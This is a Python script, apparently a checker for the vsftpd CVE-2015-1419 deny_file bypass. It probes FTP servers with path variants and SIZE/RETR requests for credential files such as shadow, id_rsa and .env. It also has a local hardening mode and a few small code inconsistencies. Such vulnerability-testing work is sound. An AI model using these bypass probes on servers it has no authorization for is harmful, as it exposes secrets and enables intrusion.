#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
vsftpd CVE-2015-1419 检测脚本
================================================================
漏洞背景（已核实，来源 SUSE / openSUSE 官方安全公告）：
  CVE-2015-1419 : "vsftpd 3.0.2 and earlier" 存在访问控制绕过，
                  成因与配置项 deny_file 的解析不正确有关。
  SUSE 公告原文 : "vsftpd config option deny_file was not handled correctly (bnc#915522)"
  官方特别备注   : "Note: deny_file shouldn't be used to restrict access, as stated
                  in the documentation. Please use more reliable methods."

  即：deny_file 的设计用途只是在目录列表(LIST)中隐藏文件，**不是访问控制机制**。
  CVE-2015-1419 是在此基础上的解析缺陷。因此判定必须做行为验证：
      文件不在 LIST 输出中，却能被 SIZE / RETR 读到  ->  访问限制被绕过。

重要前提：
  版本号不足以判定是否受影响。SUSE 全系到 SLE 12 SP5 均为在 3.0.2 上打后向移植补丁，
  因此 banner 显示 "vsFTPd 3.0.2" 无法判断状态，必须结合发行版包版本。

本脚本行为约定（安全）：
  * 全程只读：只使用 USER/PASS/SYST/FEAT/TYPE/PASV/LIST/NLST/STAT/SIZE/RETR/QUIT
  * RETR 只读取前若干字节后立即中断数据连接，不落地、不上传、不删除、不改权限
  * 内置速率控制：每个探测之间可配置间隔，避免触发服务端限制

用法：
  # 远程检测（匿名）
  python vsftpd_cve_2015_1419_check.py -t 10.0.0.51
  # 远程检测（指定凭据 + STARTTLS + 自定义字典 + JSON 输出）
  python vsftpd_cve_2015_1419_check.py -t 10.0.0.51 -u ftpadmin -P '***' --tls \
         --wordlist probes.txt --delay 0.5 --json result.json -v
  # 本机核查模式（读取 vsftpd.conf、包版本、比对发行版修复版本）
  python vsftpd_cve_2015_1419_check.py --local

作者：WorkBuddy  |  适用：授权范围内的安全测评与复测
"""

import argparse
import json
import os
import re
import socket
import ssl
import sys
import time

try:
    sys.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

# ---------------------------------------------------------------- 常量
BANNER_RE = re.compile(r'vsFTPd\s+([0-9]+\.[0-9]+\.[0-9]+)', re.I)

# 发行版已修复的 rpm 版本下限（来源 SUSE 官方公告 / OSV）
SUSE_FIXED = {
    'openSUSE 13.1': '3.0.2-10.12.1',
    'openSUSE 13.2': '3.0.2-14.9.1',
    'SLES 12':       '3.0.2-18.1',
    'SLES 12 SP1':   '3.0.2-24.1',
    'SLES 12 SP2':   '3.0.2-31.1',
    'SLES 12 SP3':   '3.0.2-39.1',
    'SLES 12 SP4+':  '3.0.2-40.11.1',
}

# 默认探测文件名：deny_file 常被用来隐藏的敏感文件 + 通用敏感文件
DEFAULT_PROBES = [
    '.htpasswd', '.htaccess', '.secret', 'secret.txt', 'passwd', 'shadow',
    'id_rsa', '.ssh/id_rsa', 'authorized_keys', '.env', '.my.cnf',
    'database.sql', 'backup.tar.gz', 'site.tar.gz', 'wp-config.php.bak',
    'config.php.bak', 'app.log', 'error.log', 'access.log', '.bash_history',
]

# deny_file 解析绕过的路径变体
VARIANTS = [
    '{n}',
    './{n}',
    '//{n}',
    './/{n}',
    '/{n}',
    '..//{n}',
    '{n} ',
    ' {n}',
    '{n}.',
    '{U}',
]


# ---------------------------------------------------------------- 极小 FTP 客户端
class FTPError(Exception):
    pass


class MiniFTP:
    """够用就好的 FTP 客户端（原生 socket，便于发送非标准路径）"""

    def __init__(self, host, port=21, timeout=10, debug=False):
        self.host, self.port, self.timeout, self.debug = host, port, timeout, debug
        self.sock = None
        self.banner = ''
        self.starttls_done = False

    # ---- 基础 IO ----
    def connect(self):
        self.sock = socket.create_connection((self.host, self.port), timeout=self.timeout)
        code, text = self._read_response()
        self.banner = text
        return text

    def _send(self, cmd):
        if self.debug:
            print('    [>] %s' % cmd.splitlines()[0])
        self.sock.sendall((cmd + '\r\n').encode('utf-8', 'surrogateescape'))

    def _readline(self):
        buf = b''
        while not buf.endswith(b'\r\n'):
            chunk = self.sock.recv(4096)
            if not chunk:
                break
            buf += chunk
        return buf.decode('utf-8', 'surrogateescape')

    def _read_response(self):
        line = self._readline()
        if not line:
            raise FTPError('连接被服务端关闭')
        code = line[:3]
        if not code.isdigit():
            raise FTPError('非标准响应: %r' % line)
        lines = [line.rstrip('\r\n')]
        # 多行响应：首行形如 "220-xxxx"，末行形如 "220 xxx"
        if len(line) > 3 and line[3] == '-':
            while True:
                nxt = self._readline()
                if not nxt:
                    break
                lines.append(nxt.rstrip('\r\n'))
                if nxt[:3] == code and (len(nxt) <= 3 or nxt[3] == ' '):
                    break
        if self.debug:
            for l in lines:
                print('    [<] %s' % l)
        return code, '\n'.join(lines)

    def cmd(self, c):
        self._send(c)
        return self._read_response()

    # ---- 数据连接 ----
    def pasv(self):
        code, resp = self.cmd('PASV')
        if code != '227':
            return None
        m = re.search(r'\((\d+),(\d+),(\d+),(\d+),(\d+),(\d+)\)', resp)
        if not m:
            return None
        ip = '.'.join(m.group(i) for i in range(1, 5))
        port = int(m.group(5)) * 256 + int(m.group(6))
        return (ip, port)

    def _data_conn(self):
        a = self.pasv()
        if not a:
            return None
        return socket.create_connection(a, timeout=self.timeout)

    def transfer(self, cmdstr, limit=None):
        """执行需要数据通道的命令，返回 (code, text, data_bytes)

        时序注意：服务端在序号 150 之后还会补发一条 226（传输完成码），
        若不把它读掉，残留响应会导致后续所有命令响应错位一格。
        """
        dsock = self._data_conn()
        if dsock is None:
            return None, 'PASV 失败', b''
        try:
            self._send(cmdstr)
            code, text = self._read_response()
            data = b''
            if code.startswith('1'):
                dsock.settimeout(self.timeout)
                try:
                    while True:
                        buf = dsock.recv(8192)
                        if not buf:
                            break
                        data += buf
                        # 只读够证据就断开，避免搬运大文件
                        if limit and len(data) >= limit:
                            break
                except socket.timeout:
                    pass
                # 读取传输完成响应（226 / 550 等），避免响应错位
                try:
                    tail_code, tail_text = self._read_response()
                    text = tail_text or text
                    code = tail_code or code
                except Exception:
                    pass
            return code, text, data
        finally:
            try:
                dsock.close()
            except Exception:
                pass

    # ---- 登录等 ----
    def starttls(self):
        code, _ = self.cmd('AUTH TLS')
        if code != '234':
            return False
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            self.sock = ctx.wrap_socket(self.sock, server_hostname=self.host)
            self.starttls_done = True
            return True
        except Exception:
            return False

    def login(self, user, pwd):
        code, text = self.cmd('USER %s' % user)
        if code == '331':
            code, text = self.cmd('PASS %s' % pwd)
        return code, text

    def quit(self):
        try:
            self.cmd('QUIT')
        except Exception:
            pass
        try:
            self.sock.close()
        except Exception:
            pass


# ---------------------------------------------------------------- 版本比对
def vnum(v):
    try:
        return tuple(int(x) for x in v.split('.'))
    except Exception:
        return (0,)


def banner_version(banner):
    m = BANNER_RE.search(banner or '')
    return m.group(1) if m else None


# ---------------------------------------------------------------- 远程检测
VERDICT_CN = {
    'CONFIRMED_VULNERABLE': '确认存在（存在列表不可见但可读取的文件）',
    'LIKELY_VULNERABLE': '大概率存在（可读文件证据存在，隐藏性证据不足）',
    'POTENTIALLY_VULNERABLE': '潜在受影响（版本在区间内，需凭据复测）',
    'NOT_VULNERABLE': '未发现可利用迹象',
    'INCONCLUSIVE': '无法判定（需凭据/网络可达性确认）',
    'ERROR': '执行异常',
}


def print_verdict(res):
    print('\n[6] 结果判定')
    v = res.get('verdict') or 'INCONCLUSIVE'
    print('    结论: %s  ——  %s' % (v, VERDICT_CN.get(v, '')))
    for ev in res.get('evidence', []):
        print('    证据: %s' % ev)
    for nt in res.get('notes', []):
        print('    提示: %s' % nt)


def check_remote(args):
    res = {
        'target': '%s:%d' % (args.target, args.port),
        'cve': 'CVE-2015-1419',
        'banner': None, 'version': None, 'syst': None, 'feat': None,
        'login_user': args.user, 'login_ok': False, 'login_code': None,
        'listing_files': [], 'listing_all_files': [], 'hidden_only': [],
        'retr_ok': [], 'size_ok': [], 'write_ok': False,
        'starttls': False, 'verdict': None, 'evidence': [], 'notes': [],
    }

    print('\n[+] 目标: %s:%d  （CVE-2015-1419 远程检测）' % (args.target, args.port))
    print('[!] 只读检测：不上传、不删除、不修改任何服务端数据\n')

    ftp = MiniFTP(args.target, args.port, timeout=args.timeout, debug=args.verbose)
    try:
        banner = ftp.connect()
        res['banner'] = banner.strip()
        ver = banner_version(banner)
        res['version'] = ver
        print('[1] Banner 指纹')
        print('    %s' % banner.strip())
        if ver:
            print('    解析版本: %s' % ver)
            if vnum(ver) <= vnum('3.0.2'):
                res['evidence'].append('版本号 %s <= 3.0.2，落在 CVE-2015-1419 影响区间' % ver)
                res['notes'].append('版本号仅能作为初判：SUSE 全系在 3.0.2 上做了后向移植补丁，'
                                    '需用 rpm -q vsftpd 或本机模式进一步确认。')
                print('    初判: 落在 <=3.0.2 影响区间（但需结合发行版包版本，见 note）')
            else:
                print('    初判: 版本高于 3.0.2，理论不受该 CVE 影响')
        else:
            print('    未能解析出版本号')

        if args.tls:
            ok = ftp.starttls()
            res['starttls'] = ok
            print('\n[2] STARTTLS: %s' % ('协商成功' if ok else '未启用或协商失败'))

        code, text = ftp.login(args.user, args.password)
        res['login_code'] = code
        print('\n[3] 登录: USER=%s -> %s %s' % (args.user, code, text.strip()[:80]))
        if code != '230':
            res['verdict'] = 'INCONCLUSIVE'
            res['evidence'].append('登录失败（代码 %s），无法执行目录与读取比对，需提供有效凭据后重测' % code)
            print('    登录失败，终止列目录类检测。')
            print_verdict(res)
            return res
        res['login_ok'] = True

        ftp.cmd('TYPE I')

        # --- 4. 目录可见性比对 ---
        print('\n[4] 目录可见性比对（LIST / LIST -a / NLST / STAT）')
        listings = {}
        for label, c in (('LIST', 'LIST'), ('LIST -a', 'LIST -a'), ('NLST', 'NLST'), ('STAT', 'STAT')):
            try:
                if c == 'STAT':
                    code2, text2 = ftp.cmd('STAT')
                    lines = [l for l in text2.splitlines()][1:] if code2.startswith('2') else []
                else:
                    code2, text2, data = ftp.transfer(c)
                    lines = [l for l in data.decode('utf-8', 'surrogateescape').splitlines() if l.strip()]
                listings[label] = lines
                print('    %-8s -> %d 行' % (label, len(lines)))
            except Exception as e:
                listings[label] = []
                print('    %-8s -> 失败 (%s)' % (label, e))

        base = set()
        for l in listings.get('LIST', []):
            parts = l.split()
            if len(parts) >= 9:
                base.add(parts[-1])
            elif l.strip():
                base.add(l.strip())
        for l in listings.get('NLST', []):
            base.add(l.strip())
        hidden_extra = []
        for l in listings.get('LIST -a', []):
            parts = l.split()
            nm = parts[-1] if len(parts) >= 9 else l.strip()
            if nm and nm not in base and nm not in ('.', '..'):
                hidden_extra.append(nm)
        print('    常规列表文件名: %d 个；-a 额外可见: %d 个' % (len(base), len(hidden_extra)))
        if hidden_extra:
            print('    -a 额外可见: %s' % ', '.join(hidden_extra[:15]))
        res['listing_files'] = sorted(base)
        res['hidden_only'] = hidden_extra

        # --- 5. deny_file 绕过：SIZE / RETR ---
        probes = list(DEFAULT_PROBES)
        if args.wordlist_file:
            try:
                probes = [l.strip() for l in open(args.wordlist_file, encoding='utf-8')
                          if l.strip() and not l.startswith('#')]
                print('    [i] 载入自定义字典: %s（%d 条）' % (args.wordlist_file, len(probes)))
            except Exception as e:
                print('    [!] 读取字典失败: %s，回退内置列表' % e)
                probes = list(DEFAULT_PROBES)

        print('\n[5] deny_file 绕过试探（%d 个探测名 × %d 种路径变体，只读）'
              % (len(probes), len(VARIANTS)))

        max_n = min(len(probes), args.max_probes)
        tested = 0
        for name in probes[:max_n]:
            variants = [v.format(n=name, U=name.upper()) for v in VARIANTS]
            if name.upper() == name:
                variants = [v.format(n=name, U=name.lower()) for v in VARIANTS]
            for path in variants:
                time.sleep(args.delay)
                hit = None
                # 首选 SIZE（开销最小）
                try:
                    c1, t1 = ftp.cmd('SIZE %s' % path)
                    if c1 == '213':
                        sz = t1.split()[1] if len(t1.split()) > 1 else '?'
                        hit = ('SIZE', path, sz)
                except Exception:
                    pass
                # 回退 RETR
                if not hit:
                    try:
                        c2, t2, data = ftp.transfer('RETR %s' % path, limit=64)
                        if c2 and c2.startswith(('1', '2')) and data:
                            hit = ('RETR', path, '%d bytes: %r' % (len(data), data[:32]))
                    except Exception:
                        pass
                tested += 1
                if hit:
                    visible = (os.path.basename(path.rstrip(' .')) in base) or (name in base)
                    mark = '命中'
                    line = '%s %s -> %s' % (hit[0], path, hit[2])
                    print('    [%s] %s%s' % (mark, line, '' if visible else '   <== 不在目录列表中'))
                    item = {'name': path, 'method': hit[0], 'detail': hit[2],
                            'in_listing': visible}
                    res['retr_ok'].append(item)
                    if not visible:
                        res['evidence'].append(
                            '文件 %s 未出现在目录列表中但可读取（%s），'
                            '符合 CVE-2015-1419 的"访问控制被绕过"行为特征' % (path, hit[0]))
                    break
            if tested >= args.max_tests:
                print('    [i] 已达最大探测次数 %d，提前结束' % args.max_tests)
                break

        # 写入权限只读判定（STOR 会真的写文件，此处用"是否存在可列目录且 PUT 被允许"不够严谨，
        # 因此只做提示：用 SIZE 失败 + 目录可列来推断不可写，实际写入检测请人工确认）
        print('\n[6] 结果判定')

    except Exception as e:
        print('[!] 检测过程异常: %s' % e)
        res['verdict'] = res.get('verdict') or 'INCONCLUSIVE'
        res['evidence'].append('执行异常: %s' % e)
        print_verdict(res)
        return res
    finally:
        try:
            ftp.quit()
        except Exception:
            pass

    # ---- 判定 ----
    bypass = [x for x in res['retr_ok'] if not x['in_listing']]
    if bypass:
        res['verdict'] = 'CONFIRMED_VULNERABLE'
    elif res['retr_ok']:
        res['verdict'] = 'LIKELY_VULNERABLE'
        res['evidence'].append('可读文件在目录列表中同时可见，"隐藏但未禁止"的证据不充分；'
                               '若服务端确实配置了 deny_file，请在主机侧核对 /etc/vsftpd.conf 后重测。')
    elif res['version'] and vnum(res['version']) <= vnum('3.0.2'):
        res['verdict'] = 'POTENTIALLY_VULNERABLE'
        res['evidence'].append('版本落在影响区间，但未测得可被读取的目标文件，'
                               '建议提供业务账号凭据或真实 deny_file 规则后复测。')
    else:
        res['verdict'] = 'NOT_VULNERABLE'

    print_verdict(res)
    return res


# ---    return res


# ---------------------------------------------------------------- 本机核查
def check_local(args):
    print('\n[+] 本机核查模式（需在目标主机上执行，root 权限更完整）\n')
    out = {'mode': 'local', 'cve': 'CVE-2015-1419', 'findings': [], 'advice': []}

    confs = ['/etc/vsftpd.conf', '/etc/vsftpd/vsftpd.conf', '/usr/local/etc/vsftpd.conf']
    conf = next((c for c in confs if os.path.exists(c)), None)
    if conf:
        print('[1] 配置文件: %s' % conf)
        body = open(conf, encoding='utf-8', errors='ignore').read()
        for key in ('deny_file', 'hide_file', 'anonymous_enable', 'local_enable',
                    'write_enable', 'chroot_local_user', 'ssl_enable', 'force_local_logins_ssl'):
            got = [l.strip() for l in body.splitlines() if l.strip().lower().startswith(key + '=')]
            if got:
                print('    %s' % '; '.join(got))
                out['findings'].append('; '.join(got))
        if re.search(r'^\s*deny_file\s*=', body, re.M | re.I):
            out['advice'].append('检测到 deny_file 配置。官方明确说明 deny_file 不能用于访问控制，'
                                 '请改用文件系统权限（chmod/chown）或 chroot + 目录隔离实现。')
        else:
            print('    (未发现 deny_file 配置)')
            out['advice'].append('未配置 deny_file：该 CVE 的触发条件不成立，'
                                 '但仍建议升级版本以获得其他修复。')
    else:
        print('[1] 未找到 vsftpd 配置文件于 %s' % ', '.join(confs))

    print('\n[2] 包版本：')
    for cmdp in ('dpkg -l vsftpd 2>/dev/null | tail -2',
                 'rpm -q vsftpd 2>/dev/null',
                 'vsftpd -v 2>&1 | head -3'):
        r = os.popen(cmdp).read().strip()
        if r:
            print('    $ %s\n      %s' % (cmdp, r.replace('\n', '\n      ')))
            out['findings'].append(r.replace('\n', ' | '))
            break

    if os.path.exists('/etc/os-release'):
        osr = open('/etc/os-release', encoding='utf-8', errors='ignore').read()
        m = re.search(r'PRETTY_NAME="([^"]+)"', osr)
        distro = m.group(1) if m else osr.strip().splitlines()[0]
        print('\n[3] 发行版: %s' % distro)
        if 'SUSE' in distro or 'SLES' in distro or 'openSUSE' in distro:
            print('    SUSE 系修复版本参考（须 >= 对应版本）：')
            for k, v in SUSE_FIXED.items():
                print('      %-16s %s' % (k, v))
            out['advice'].append('SUSE 系：用 rpm -q vsftpd 比对上表，低于对应版本即为未修复。')
        else:
            print('    非 SUSE 系：请用以下命令核实发行版是否已对 CVE-2015-1419 打补丁：')
            print('      Debian/Ubuntu: apt-get changelog vsftpd 2>/dev/null | grep -i 1419')
            print('      RHEL/CentOS  : rpm -q --changelog vsftpd | grep -i 1419')
            out['advice'].append('Debian/RHEL 系必须核对 changelog 是否包含 CVE-2015-1419 修复，'
                                 '仅凭上游版本号会误判。')

    print('\n[4] 加固建议：')
    for a in out['advice']:
        print('    - %s' % a)
    print('    - 通用：升级至 vsftpd 3.0.5；非必需关闭 21 端口改走 SFTP；')
    print('           anonymous_enable=NO；local_enable 最小化；chroot_local_user=YES；')
    print('           敏感访问改用文件系统权限控制，而不是 deny_file。')
    return out


# ---------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(
        description='vsftpd CVE-2015-1419 (deny_file 访问控制绕过) 检测脚本',
        formatter_class=argparse.RawTextHelpFormatter)
    ap.add_argument('-t', '--target', help='目标主机 IP 或域名')
    ap.add_argument('-p', '--port', type=int, default=21)
    ap.add_argument('-u', '--user', default='anonymous')
    ap.add_argument('-P', '--password', default='anonymous@')
    ap.add_argument('--tls', action='store_true', help='尝试 AUTH TLS（STARTTLS）')
    ap.add_argument('--wordlist-file', help='自定义探测文件名字典（一行一个）')
    ap.add_argument('--delay', type=float, default=0.2, help='每次探测间隔秒数，默认 0.2')
    ap.add_argument('--max-probes', type=int, default=40, help='最多探测多少个文件名，默认 40')
    ap.add_argument('--max-tests', type=int, default=400, help='最多发送多少次探测请求，默认 400')
    ap.add_argument('--timeout', type=float, default=10)
    ap.add_argument('--json', help='结果输出为 JSON 文件')
    ap.add_argument('-v', '--verbose', action='store_true')
    ap.add_argument('--local', action='store_true', help='本机核查模式（读配置 + 包版本）')
    args = ap.parse_args()

    print('=' * 72)
    print(' vsftpd CVE-2015-1419 检测脚本')
    print(' 判定口径：deny_file 仅做列表隐藏，若文件不可见于 LIST 却可被 RETR/SIZE 读取，')
    print('           即为访问限制被绕过（CVE-2015-1419 行为成立）')
    print(' 使用前请确认已获得书面授权；本脚本为只读检测')
    print('=' * 72)

    if args.local:
        res = check_local(args)
    elif args.target:
        res = check_remote(args)
    else:
        ap.print_help()
        print('\n[!] 请使用 -t 指定远程目标，或使用 --local 做本机核查。')
        sys.exit(1)

    if args.json:
        try:
            json.dump(res, open(args.json, 'w', encoding='utf-8'), ensure_ascii=False, indent=2)
            print('\n[+] JSON 结果已写入: %s' % args.json)
        except Exception as e:
            print('[!] 写入 JSON 失败: %s' % e)

    print('\n' + '=' * 72)


if __name__ == '__main__':
    main()
